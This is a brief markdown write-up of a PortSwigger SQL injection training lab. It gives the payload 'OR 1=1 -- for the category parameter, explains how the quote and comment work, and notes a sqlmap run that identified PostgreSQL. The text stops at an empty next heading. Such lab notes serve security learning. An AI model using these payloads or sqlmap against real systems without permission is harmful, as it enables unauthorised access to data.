## APPRENTICE

### SQL injection vulnerability in WHERE clause allowing [retrieval of hidden data](https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data)

***Modify the `category` parameter, giving it the truthy value.***

-
    ```sql
    'OR 1=1 --
    ```

- NOTE<br>
    Single quote **'** escapes the quotes and -- adds comments after anything else!
    <br>`sqlmap -u <URL> --batch` revealed that the DBMS was PostgreSQL.

## PRACTITIONER
